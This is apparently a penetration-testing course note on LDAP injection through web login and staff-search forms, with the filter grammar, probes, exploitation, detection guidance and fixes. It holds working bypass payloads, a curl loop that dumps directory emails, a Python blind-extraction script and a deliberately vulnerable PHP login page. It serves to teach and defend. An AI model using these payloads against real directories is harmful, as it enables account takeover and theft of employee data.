# LDAP Injection in Web Applications

LDAP injection reaches a web application through the two most ordinary forms on a corporate intranet — the login box and the staff directory search — and the reason it survives there is that developers reach for SQL instincts that do not transfer: there are no quotes to escape, no comment marker to end the statement, and the one payload that always works is a single asterisk.

> [!warning] Authorized testing only
> A successful filter injection authenticates you as a real employee, dumps a real staff directory, or answers "is this user an administrator?" with an answer you chose. Wildcard searches against a production directory can also return tens of thousands of entries and put measurable load on a domain controller. Run these techniques only against systems you own or hold explicit written authorisation to test, and build the local lab described later in this note before touching anything shared.

---

## Overview

`CWE-90: Improper Neutralization of Special Elements used in an LDAP Query ('LDAP Injection')` describes a query built by pasting strings together — the same root cause as SQL injection — but expressed in a query language whose shape is completely different. An LDAP search filter is a **fully parenthesised prefix expression**: every term is bracketed, the boolean operator comes first, and the whole string must balance. A single unescaped `(`, `)` or `*` in an attacker-controlled value changes the tree the directory server evaluates.

In a web application this matters because directory-backed features are almost always the *oldest* code in the stack. An intranet portal, an HR self-service page, a "find a colleague" box, a helpdesk ticket assignee picker — these were written to talk to Active Directory or OpenLDAP years before the current framework arrived, and they are frequently the last place still concatenating a filter by hand while every SQL query in the same codebase has been parameterised.

The single most valuable payload is also the least dramatic. `*` alone is *always* valid filter syntax — it is the `present` production of the grammar, meaning "this attribute exists" — so it produces no parse error, no malformed-filter log line, and no 500 page. It simply turns a lookup for one person into a lookup for everyone. Test for the wildcard before anything else.

> [!note] Course boundary
> This note owns the **web path**: HTML login and search forms, query-string parameters, and the PHP, Java and Node code that builds a filter from them. LDAP Injection in APIs in the API Security course covers the same weakness reached through a JSON API — type confusion in a documented string field, gateway-fronted endpoints, and OpenAPI-driven parameter discovery. Read both.

---

## How It Works

### The grammar you are breaking

[RFC 4515](https://www.rfc-editor.org/rfc/rfc4515.html) — *LDAP: String Representation of Search Filters* — defines the string form in Section 3:

```text
filter     = "(" filtercomp ")"
filtercomp = and / or / not / item
and        = "&" filterlist          ; (&(a=1)(b=2))   — all must match
or         = "|" filterlist          ; (|(a=1)(b=2))   — any may match
not        = "!" filter              ; (!(a=1))        — must not match
item       = simple / present / substring / extensible
simple     = attr filtertype assertionvalue
filtertype = "=" / "~=" / ">=" / "<="
present    = attr "=" "*"            ; (mail=*)        — attribute exists
substring  = attr "=" [initial] any [final]   ; (cn=ad*n)
extensible = attr [":dn"] [":" matchingrule] ":=" value
```

Three consequences shape every test you will run:

- **`*` is structurally significant inside a value.** `(cn=*)` is a presence test and `(cn=a*b)` is a substring test, so a value containing `*` is never a literal comparison. This is why the wildcard is both the safest probe and the most effective payload.
- **There is no `<` and no `>`,** only `>=` and `<=`, and they compare with the attribute's ORDERING matching rule. Many attribute types do not define one, so an ordering filter on the wrong attribute returns a protocol error rather than a result.
- **`(` and `)` are the only grouping characters and the filter must balance.** This is why some classic payloads succeed on one directory and fail on another: the ones that leave a *trailing* second filter depend entirely on how lenient the client library's parser is.

### The escaping that should have been applied — and the second rule people miss

RFC 4515 Section 3 requires the octets for `*`, `(`, `)`, `\` and NUL, when they appear inside an assertion value, to be written as a backslash followed by two hex digits. Microsoft's ADSI [Search Filter Syntax](https://learn.microsoft.com/en-us/windows/win32/adsi/search-filter-syntax) reference lists the same set plus `/`:

| Character | Escaped form | Source |
| --- | --- | --- |
| `*` | `\2a` | RFC 4515 §3 |
| `(` | `\28` | RFC 4515 §3 |
| `)` | `\29` | RFC 4515 §3 |
| `\` | `\5c` | RFC 4515 §3 |
| NUL | `\00` | RFC 4515 §3 |
| `/` | `\2f` | ADSI (Active Directory) |

A **distinguished name** uses a completely different rule. [RFC 4514](https://www.rfc-editor.org/rfc/rfc4514.html) escapes `\ # + < > , ; " =` plus a leading or trailing space, and the OWASP LDAP Injection Prevention Cheat Sheet notes that `* ( ) . & - _ [ ] \` ~ | @ $ % ^ ? : { } ! '` are *allowed unescaped* in a DN. So a codebase that escapes correctly for filters and then builds a bind DN with the same helper is still injectable — on the DN side, where `,` and `+` are the dangerous characters and `*` is not. Look for both sinks.

### Where a web application builds a filter

Three shapes recur, and you can usually recognise them from the outside.

**1. The login form.** Either a one-step filter that tests the password inside the query…

```text
(&(uid=$username)(userPassword=$password))
```

…or, far more commonly, **search-then-bind**: search for the entry by username, take the DN from the result, then `BIND` with that DN and the supplied password. The search stage is the injectable one, and injecting there chooses *which entry gets bound*.

An HTML login form gives you something an API parameter often does not: **two attacker-controlled fields reaching the same filter in one request**. When a payload in `username` is rejected by a strict parser, the same request can carry a balanced payload in `password`, and vice versa. Always vary both, independently and together.

**2. The people-search box.** Typically an OR across the display attributes, because the UI has one field:

```text
(&(objectClass=person)(|(cn=$q)(mail=$q)(sn=$q)))
```

Wildcard injection here is trivially effective and frequently looks like a feature rather than a bug, which is why it is under-reported.

**3. The group-membership check.** The most damaging, because the answer is a boolean the application trusts:

```text
(&(objectClass=groupOfNames)(cn=$group)(member=$userDN))
```

A page that decides "show the admin menu" from a filter you can influence is an authorisation bypass, not merely a data leak.

### Why `*)(uid=*` works — and when it does not

Substitute a payload into the one-step login filter:

```text
template : (&(uid=$username)(userPassword=$password))
payload  : *)(uid=*
result   : (&(uid=*)(uid=*)(userPassword=hunter2))
```

That is **syntactically valid** — an `&` over three terms — and it proves the injection, but it bypasses nothing, because the password term is still ANDed in. This is the structural fact that trips up testers arriving from SQL: *you cannot delete an ANDed sibling term from inside a value.* You can only add terms, or terminate the filter early and hope the parser discards the remainder:

```text
payload  : *))(|(uid=*
result   : (&(uid=*))(|(uid=*)(userPassword=hunter2))
           ^^^^^^^^^^^ complete, valid, always true
                       ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^ trailing garbage
```

Some client libraries parse the first complete filter and ignore the rest; strict ones reject the whole string. When that fails, use the *other* form field — the password — where a fully balanced bypass exists:

```text
template : (&(uid=alice)(userPassword=$password))
payload  : *
result   : (&(uid=alice)(userPassword=*))
```

`(userPassword=*)` is a presence test: true for any entry that *has* a password. Balanced, valid, and a complete authentication bypass — with one caveat to check before reporting it as a non-finding. Many directories deliberately refuse presence and substring matching on `userPassword`, because the attribute's matching rules and ACLs are restricted to equality, so the term evaluates false or errors. It works far more often against home-grown schemas and lab directories than against a hardened Active Directory, and against search-then-bind logins the interesting stage was the search anyway.

### Encoding: getting the payload through the browser layer intact

The metacharacters must survive the request container first — `*`→`%2A`, `(`→`%28`, `)`→`%29`, `\`→`%5C`, and `&`→`%26` (mandatory: an unencoded `&` ends the parameter). Two web-specific traps follow. If a reverse proxy or framework performs an extra decode pass, `%252A` arrives as `%2A` and then as `*`, so test double encoding whenever single encoding is filtered. And a payload typed into a browser form field is encoded correctly by the browser but must be encoded by hand in `curl` or Repeater.

---

## Finding It

> [!note] Lab prerequisites
> `ldapsearch` is present on this host (`/usr/bin/ldapsearch`, OpenLDAP 2.6.10), so you can replay a filter directly against a test directory and see what the *server* does with it before attributing a behaviour to the web application. Note that `ldapsearch` binds before it parses the filter, so filter-syntax validation requires a reachable directory — run a container-based OpenLDAP for the lab rather than expecting local parse errors.

### Step 1 — Recognise the directory-backed page

LDAP-backed features announce themselves in vocabulary and context:

```bash
curl -s https://intranet.example/directory | \
  grep -ioE 'samaccountname|distinguishedname|memberof|objectclass|ou=|dc=|givenname|userprincipalname'
```

Supporting signals: a login page that asks for a "network", "domain" or "corporate" account; Kerberos or NTLM SSO offered alongside the form; 389/636/3268 in the scope document; an error page mentioning `javax.naming`, `System.DirectoryServices` or `ldap_search`.

### Step 2 — The wildcard probe, first and always

Do this before anything that can produce a parse error. Baseline:

```http
GET /directory/search?q=smith HTTP/1.1
Host: intranet.example
Cookie: JSESSIONID=A1B2C3D4E5F6
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 3412

<!doctype html><html><body><table id="results">
<tr><td>Smith, Jane</td><td>jane.smith@example.com</td></tr>
<tr><td>Smith, Robert</td><td>robert.smith@example.com</td></tr>
</table><p>2 results</p></body></html>
```

Probe:

```http
GET /directory/search?q=%2A HTTP/1.1
Host: intranet.example
Cookie: JSESSIONID=A1B2C3D4E5F6
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 284119

<!doctype html><html><body><table id="results">
<tr><td>Aaronson, Kim</td><td>kim.aaronson@example.com</td></tr>
...
</table><p>4,812 results</p></body></html>
```

Four thousand results for a one-character search is the finding. No error was raised, nothing was malformed, and the directory did exactly what it was asked.

If the application declines the bare wildcard, try it as a substring, which is legal in more places:

```text
q=s*        ->  (cn=s*)      substring — everyone whose cn starts with s
q=*s*       ->  (cn=*s*)     substring — everyone whose cn contains s
```

### Step 3 — The parenthesis probe: prove the value reaches the filter

An unbalanced `(` cannot parse, so a differential here is strong evidence:

```http
POST /directory/search HTTP/1.1
Host: intranet.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Cookie: JSESSIONID=A1B2C3D4E5F6

q=smit%28
```

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Content-Length: 1204

<!doctype html><html><body><h1>Application error</h1>
<pre>javax.naming.directory.InvalidSearchFilterException: Unbalanced parenthesis</pre>
</body></html>
```

Error signatures worth grepping for across the whole application:

```text
InvalidSearchFilterException            Java / JNDI
javax.naming.NamingException            Java / JNDI
Bad search filter                       OpenLDAP client (ldap_str2filter)
LDAP_FILTER_ERROR / error code 87       Win32 / ADSI
System.DirectoryServices.Protocols      .NET
ldap_search(): Search: Bad search filter PHP
invalid filter / protocol error          generic server response
```

Then run the metacharacters in isolation and tabulate. Each one tells you something different:

| Payload | Encoded | Meaning of a change in response |
| --- | --- | --- |
| `*` | `%2A` | Value reaches the filter unescaped; wildcard active. |
| `(` | `%28` | Unbalanced — a parse error proves no escaping. |
| `)` | `%29` | Same, from the other side; also closes the current term. |
| `\` | `%5C` | A lone backslash is an invalid escape sequence. |
| `)(cn=*` | `%29%28cn%3D%2A` | Term injection into an `&` or `|` list. |
| `*))(\|(cn=*` | `%2A%29%29%28%7C%28cn%3D%2A` | Early termination plus trailing filter — parser-dependent. |
| `\2a` | `%5C32a` | If this returns everyone, the application is *double*-unescaping. |

### Step 4 — The four login-form tests that matter

Run all four, because each one fails for a different reason and a single negative proves nothing:

```text
1.  username=*                 password=<valid-for-someone>
2.  username=admin             password=*
3.  username=*)(uid=*          password=x
4.  username=admin             password=<empty string>
```

Test 4 is not injection at all, but it lives on the same form. [RFC 4513](https://www.rfc-editor.org/rfc/rfc4513.html) Section 5.1.2 defines the **unauthenticated authentication mechanism** — a simple `BIND` with a non-empty DN and a zero-length password. The RFC says servers "SHOULD by default fail Unauthenticated Bind requests", and that clients "SHOULD disallow an empty password input to a Name/Password Authentication user interface", which is precisely what a form handler that passes an empty string straight to a bind fails to do. Send both an empty-string password and a request with the password field *omitted entirely* — frameworks treat those differently.

### Step 5 — The PHP and Node parameter-parsing angle

PHP's `parse_str()` reads brackets in a parameter name as array syntax, so `username[]=x` delivers an **array** where the code expected a string. When that array is interpolated into a filter, PHP converts it to the literal text `Array` and emits `Array to string conversion` — which is not itself exploitable, but is an excellent oracle: it proves the value is being **concatenated into a string** rather than passed to an escaping helper or a parameterised search.

```http
POST /login HTTP/1.1
Host: intranet.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 27

username[]=x&password=y
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<br /><b>Warning</b>:  Array to string conversion in <b>/var/www/html/login.php</b> on line <b>14</b><br />
<p class="error">Invalid credentials</p>
```

Line 14 of `login.php` is your sink. In Node, the equivalent tell is `[object Object]` appearing in an error or in an echoed search term.

---

## Exploitation

### Authentication bypass on a one-step filter

Complete exchange against the `(&(uid=$username)(userPassword=$password))` template. Note the encoding of `*` and `(`/`)` in the body:

```http
POST /login HTTP/1.1
Host: intranet.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 40
Origin: https://intranet.example

username=admin&password=%2A
```

```http
HTTP/1.1 302 Found
Location: /portal
Set-Cookie: JSESSIONID=9F8E7D6C5B4A3210; Path=/; HttpOnly; Secure; SameSite=Lax
Content-Length: 0
```

### Wildcard enumeration of the whole directory

Against a people-search endpoint, the wildcard plus a paging parameter dumps the staff list — names, email addresses, job titles, phone numbers, manager relationships, sometimes office locations. That is a substantial [[Personally-Identifiable-Information-(PII)]] disclosure in its own right, and it is also the input to every subsequent phase: a full username list feeds password spraying, and the manager graph feeds pretexting.

```bash
# Page through everything the search endpoint will return
for page in $(seq 0 200); do
  curl -s -b "$COOKIE" \
    "https://intranet.example/directory/search?q=%2A&page=$page" \
  | grep -oE '[A-Za-z0-9._%-]+@example\.com'
done | sort -u > employees.txt
wc -l employees.txt
```

### Blind attribute extraction — without a `substring()` function

This is where LDAP diverges sharply from SQL and XPath. There is **no `SUBSTRING()` and no `LENGTH()`** to call. The substring production of the grammar *is* the extraction primitive: `(attr=a*)` is true when the value begins with `a`. So you walk the value forward, one character per request, using `initial*` patterns, and you detect the end by the moment no candidate extends the prefix.

Character discovery on a search endpoint whose response count you can read:

```text
q=a*    -> 312 results     q=b*    -> 0 results     q=c*    -> 88 results
```

Against a login form the oracle is the 302/401 differential instead. A complete driver:

```python
#!/usr/bin/env python3
"""Blind LDAP attribute extraction through a web login form.

Assumes the filter is (&(uid=<username>)(userPassword=<password>)) or a
search-then-bind whose search stage echoes success. Authorised testing only.
"""
import string
import requests

BASE     = "http://127.0.0.1:8080/login.php"
ATTR     = "description"          # attribute to read out of the target entry
TARGET   = "admin"                # entry to read it from
SUCCESS  = "Welcome"              # marker present only on a filter match
CHARSET  = string.printable.replace("*", "").replace("(", "").replace(")", "").replace("\\", "")

def oracle(prefix: str) -> bool:
    """Inject a second ANDed term testing ATTR against 'prefix*'."""
    payload = f"{TARGET})({ATTR}={prefix}*"      # closes uid=, adds our term
    r = requests.post(BASE, data={"username": payload, "password": "*"}, timeout=10)
    return SUCCESS in r.text

def extract(max_len: int = 128) -> str:
    found = ""
    while len(found) < max_len:
        for c in CHARSET:
            if oracle(found + c):
                found += c
                print(f"[+] {ATTR} = {found}", flush=True)
                break
        else:
            return found                          # nothing extends it: done
    return found

if __name__ == "__main__":
    print(f"[*] {ATTR} of {TARGET} = {extract()!r}")
```

The injected filter for `username = admin)(description=S*` and `password = *` resolves to:

```text
(&(uid=admin)(description=S*)(userPassword=*))
```

— balanced, valid, and true only when the description begins with `S`. Because the term is ANDed rather than appended after a closing bracket, this works even against strict parsers that reject the trailing-filter payloads.

Attributes worth reading before you start guessing: `description` (very often holds a note, sometimes a password), `mail`, `title`, `telephoneNumber`, `memberOf`, `userPrincipalName`, `sAMAccountName`, `homeDirectory`, `scriptPath`, `info`, and on Active Directory `userAccountControl`.

### Active Directory extras

Microsoft implements three extensible matching-rule OIDs, documented in the ADSI reference:

| OID | Identifier | Use |
| --- | --- | --- |
| `1.2.840.113556.1.4.803` | `LDAP_MATCHING_RULE_BIT_AND` | Match only if **all** bits are set. |
| `1.2.840.113556.1.4.804` | `LDAP_MATCHING_RULE_BIT_OR` | Match if **any** bit is set. |
| `1.2.840.113556.1.4.1941` | `LDAP_MATCHING_RULE_IN_CHAIN` | Walk the ancestry chain; DN-valued attributes only. |

Injected into a search box, these turn a directory listing into a targeted account hunt:

```text
# Accounts with "password never expires" (UF_DONT_EXPIRE_PASSWD = 0x10000 = 65536)
q=*)(userAccountControl:1.2.840.113556.1.4.803:=65536

# Disabled accounts (UF_ACCOUNTDISABLE = 0x2)
q=*)(userAccountControl:1.2.840.113556.1.4.803:=2

# Nested membership: is this user, transitively, in Domain Admins?
q=*)(memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=example,DC=com
```

The last one is the group-membership bypass in its most useful form. Where the application itself performs `(&(cn=$group)(member=$userDN))` to decide whether to show privileged UI, injecting `*` into `$group` — or replacing the group term outright — makes the check answer yes.

### DN injection

If the application builds a bind DN rather than a filter, the RFC 4514 character set applies instead:

```text
template : uid=$username,ou=people,dc=example,dc=com
payload  : admin,ou=admins,dc=example,dc=com,cn=x
```

Whether that resolves depends on the directory's tree and how the client normalises the DN, but the test costs one request and the escaping bug it reveals is real even when the exploit is not.

### Building the lab

A complete, deliberately vulnerable PHP login page. Point it at a container-run OpenLDAP; never expose it.

```php
<?php
// ldapi-lab.php — php -S 127.0.0.1:8080 ldapi-lab.php
// Directory: docker run -p 389:389 -e LDAP_ORGANISATION=Example \
//   -e LDAP_DOMAIN=example.com -e LDAP_ADMIN_PASSWORD=labpass osixia/openldap
$ds = ldap_connect('ldap://127.0.0.1:389');
ldap_set_option($ds, LDAP_OPT_PROTOCOL_VERSION, 3);
ldap_bind($ds, 'cn=admin,dc=example,dc=com', 'labpass');   // service account

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $u = $_POST['username'] ?? '';
    $p = $_POST['password'] ?? '';

    // VULNERABLE: both values are concatenated straight into the filter,
    // and the password is tested INSIDE the query rather than by a bind.
    $filter = "(&(uid=$u)(userPassword=$p))";
    echo "<!-- filter: " . htmlspecialchars($filter) . " -->\n";

    $sr  = ldap_search($ds, 'ou=people,dc=example,dc=com', $filter, ['uid', 'cn', 'description']);
    $res = ldap_get_entries($ds, $sr);
    exit($res['count'] > 0
        ? '<h1>Welcome, ' . htmlspecialchars($res[0]['cn'][0]) . '</h1>'
        : '<p class="error">Invalid credentials</p>');
}
?>
<form method="post">
  <input name="username" placeholder="username">
  <input name="password" type="password" placeholder="password">
  <button>Log in</button>
</form>
```

The echoed filter comment is a teaching aid — remove it and re-run the tests blind once you can predict the outcomes. Confirm what the *server* thinks of each filter with `ldapsearch` before blaming the application:

```bash
ldapsearch -x -H ldap://127.0.0.1:389 -D 'cn=admin,dc=example,dc=com' -w labpass \
  -b 'ou=people,dc=example,dc=com' '(&(uid=*)(userPassword=*))' uid cn
```

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Authentication bypass as an arbitrary user | `*` or `*)(uid=*` in a one-step login filter | Critical |
| Authentication bypass as a *chosen* user | Username pinned, `*` injected into the password term | Critical |
| Authorisation bypass (privileged UI unlocked) | Injection into a group-membership filter | Critical |
| Full staff-directory disclosure | `*` in a people-search box, paged | High |
| Extraction of arbitrary attributes | Anchored `initial*` substring oracle, one character per request | High |
| Targeted account discovery on AD | Extensible-match OIDs against `userAccountControl` / `memberOf` | Medium to High |
| Credential material in `description` / `info` | Same extraction, applied to the attributes admins misuse | Critical when present |
| Unauthenticated bind accepted (empty password) | RFC 4513 §5.1.2 default relaxed and the form forwards `""` | Critical |
| DN injection at bind time | RFC 4514 characters unescaped in a constructed DN | High |
| Denial of service / DC load | Unindexed wildcard searches over a large directory | Medium |

Downstream impact is what makes this worth escalating in a report. A directory dump is not just PII — it is the authoritative username list for the entire organisation, and every account it names is now a spraying target.

---

## Detection

**In the application.** Log the *constructed filter*, not just the input, at debug level in non-production and as a security event when it contains structural characters. An assertion is more useful than a signature: if the value that will be interpolated contains any of `* ( ) \` or a NUL byte and the code did not call an escaping helper, that is a defect regardless of intent.

```php
// Detection helper: does the value carry filter syntax?
if (preg_match('/[*()\\\\\x00]/', $u)) {
    error_log(sprintf('ldap_filter_metachar user=%s ip=%s raw=%s',
        session_id(), $_SERVER['REMOTE_ADDR'], addcslashes($u, "\0..\37")));
}
```

**In OpenLDAP.** Set `loglevel stats filter` in `slapd.conf` (or `cn=config`) so the search filter itself is logged, then hunt for filters the application should never produce:

```bash
# Wildcards on an identity attribute
grep -E 'SRCH base=.*filter="\(&?\(uid=\*' /var/log/slapd.log
# Near-identical substring filters = character-by-character extraction
grep -oE 'filter="[^"]+"' /var/log/slapd.log | sort | uniq -c | sort -rn | head
```

**In Active Directory.** Event ID **1644** in the Directory Service log records expensive, inefficient and long-running LDAP searches, including the filter text. It is off by default: set `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\NTDS\Diagnostics\Field Engineering` to `5` (no restart required), collect, then reset it to `0` — verbosity 5 is noisy and Microsoft's guidance is to leave it on only while actively collecting. When the *Search Time Threshold (msecs)* value is unset or `0`, the default threshold is 30,000 ms.

**Indicators to alert on.**

- A search filter containing `*` on `uid`, `sAMAccountName`, `cn` or `userPassword` where the application's known filters are equality-only.
- Any filter containing an extensible-match OID (`1.2.840.113556.1.4.803`, `.804`, `.1941`) originating from a web-tier service account that has never issued one before.
- A burst of substring filters differing by one trailing character — the extraction signature.
- Result-set sizes far above the application's page size, or `sizeLimitExceeded` responses to the web tier.
- Successful binds with a zero-length password (RFC 4513 unauthenticated bind).

**In web logs.** Grep historic access logs for `%2A`, `%28`, `%29` and `%5C` in parameters named `q`, `search`, `user`, `username`, `uid`, `name`, `filter` or `dn`.

---

## Remediation

**1. Escape every value with a context-correct helper — filter and DN are different.** PHP has shipped `ldap_escape()` since **PHP 5.6.0**:

```php
// Signature: ldap_escape(string $value, string $ignore = "", int $flags = 0): string
$mail   = ldap_escape($_POST['mail'], "", LDAP_ESCAPE_FILTER);
$filter = "(mail=$mail)";
$sr     = ldap_search($ds, $base, $filter, ['sn', 'givenname', 'mail']);

// A DN needs the OTHER flag — LDAP_ESCAPE_FILTER is wrong here:
$dn = 'uid=' . ldap_escape($_POST['username'], "", LDAP_ESCAPE_DN) . ',ou=people,dc=example,dc=com';
```

If neither flag is passed, `ldap_escape()` escapes every character, which is safe but usually not what the caller wants.

**2. Better: hand the values to the API as arguments, not as text.** JNDI supports a parameterised search where the provider performs the escaping, which is the closest LDAP equivalent of a prepared statement:

```java
// Secure: {0} is substituted and escaped by the provider
String filter = "(&(uid={0})(objectClass=person))";
NamingEnumeration<SearchResult> results =
    ctx.search("ou=users,dc=example,dc=com", filter, new Object[]{ userInput }, controls);
```

Framework equivalents: Spring LDAP's filter builder classes (`EqualsFilter`, `AndFilter`) rather than string concatenation; in .NET, `Encoder.LdapFilterEncode()` for filters and `Encoder.LdapDistinguishedNameEncode()` for DNs, per the OWASP cheat sheet; in Node, `ldapjs` filter objects instead of a hand-built string.

**3. Allow-list the input before it ever reaches the filter.** Usernames and search terms have narrow legitimate character sets, and a reject-on-mismatch check is easier to review than an escaping call buried three layers down:

```java
if (!userSN.matches("[\\w\\s.-]{1,64}")) {
    throw new IllegalArgumentException("Invalid input");
}
```

**4. Authenticate with a bind, never with a filter.** Search for the entry by username, take its DN, then `BIND` as that DN with the supplied password and let the directory decide. This removes `userPassword` from the filter entirely, so the `(userPassword=*)` bypass has nothing to target.

**5. Reject empty passwords explicitly, at the application.** RFC 4513 Section 5.1.2's guidance that clients "SHOULD disallow an empty password input to a Name/Password Authentication user interface" is the application's job. Check for a zero-length or missing password before calling bind, and do not rely on the directory having the safe default.

**6. Give the web tier a least-privilege service account, and review the sink.** The bind account used for searching should read only the attributes the feature needs, under only the subtree it needs, with server-side size and time limits configured — a successful injection then returns a truncated result set rather than the directory. In source review — see [[Source-Code-Review-Methodology]] — grep for `ldap_search(`, `ldap_list(`, `ldap_read(`, `DirectorySearcher`, `SearchRequest`, `ctx.search(` and `LdapContext`. For each hit, check whether the filter is a constant with parameters supplied separately, or a value built with `.` / `+` / interpolation. The second form is the bug.

---

## References

- [RFC 4515 — LDAP: String Representation of Search Filters](https://www.rfc-editor.org/rfc/rfc4515.html) — the filter grammar (§3) and the required escaping of `*`, `(`, `)`, `\` and NUL.
- [RFC 4514 — LDAP: String Representation of Distinguished Names](https://www.rfc-editor.org/rfc/rfc4514.html) — the different DN escaping rule.
- [RFC 4513 — LDAP: Authentication Methods and Security Mechanisms](https://www.rfc-editor.org/rfc/rfc4513.html) — §5.1.2, unauthenticated authentication mechanism.
- [Microsoft — Search Filter Syntax (ADSI)](https://learn.microsoft.com/en-us/windows/win32/adsi/search-filter-syntax) — the escape table including `/` → `\2f`, and the extensible matching-rule OIDs.
- [Microsoft — Event ID 1644 when LDAP queries are run](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/ldap-queries-run-slowly) — Field Engineering diagnostic logging and search thresholds.
- [OWASP Cheat Sheet — LDAP Injection Prevention](https://cheatsheetseries.owasp.org/cheatsheets/LDAP_Injection_Prevention_Cheat_Sheet.html) — escaping tables, the JNDI parameterised-search pattern, and the .NET encoders.
- [PHP Manual — `ldap_escape`](https://www.php.net/manual/en/function.ldap-escape.php) — available since PHP 5.6.0; `LDAP_ESCAPE_FILTER` and `LDAP_ESCAPE_DN`.
- [OWASP Web Security Testing Guide — Testing for LDAP Injection (WSTG-INPV-06)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/06-Testing_for_LDAP_Injection)
- [CWE-90: Improper Neutralization of Special Elements used in an LDAP Query](https://cwe.mitre.org/data/definitions/90.html)
- [PayloadsAllTheThings — LDAP Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/LDAP%20Injection)

---

## Related

- LDAP Injection in APIs — the same weakness reached through a JSON API, with type confusion and OpenAPI-driven discovery.
- [[NoSQL-Injection-in-Web-Applications]] — the other non-SQL query language reachable from a web form; contrast operator objects with filter metacharacters.
- [[SQL-Injection(SQLi)]] — the instincts that do *not* transfer: no quotes, no comment marker, no way to drop an ANDed sibling term.
- [[XPath-Injection]] — the closest analogue for blind extraction, and a useful contrast because XPath *does* have `substring()` and `string-length()`.
- [[Blind-SQL-Injection]] — the boolean-oracle discipline behind the `initial*` character walk.
- [[Testing-for-Bypassing-Authentication-Schema]] — where the login-form tests in this note belong in the wider authentication test plan.
- [[Username-User-Email-Enumeration]] — the wildcard search is the fastest username-list source an intranet will ever give you.
- [[Personally-Identifiable-Information-(PII)]] — a directory dump is a PII incident before it is anything else.
- [[JNDI-Injection-and-Log4Shell]] — the adjacent risk when user input reaches a JNDI lookup rather than a search filter.
- [[Source-Code-Review-Methodology]] — grepping the search sinks finds these faster than black-box probing.
- [[Injection/Readme|Injection Attacks]] — module hub.
